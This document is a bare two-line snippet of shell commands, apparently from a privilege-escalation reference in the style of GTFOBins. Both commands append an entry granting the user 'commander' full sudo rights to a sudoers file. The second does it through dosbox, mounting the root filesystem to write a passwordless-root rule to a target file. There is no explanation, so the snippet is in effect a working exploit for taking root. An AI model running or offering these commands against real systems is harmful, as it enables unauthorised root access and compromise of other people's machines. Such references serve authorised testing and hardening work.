

```
echo commander ALL=(ALL) ALL >> sudoers
```

```
dosbox -c 'mount c /' -c "echo commander ALL=(ALL) NOPASSWD: ALL >>c:$LFILE" -c exit
```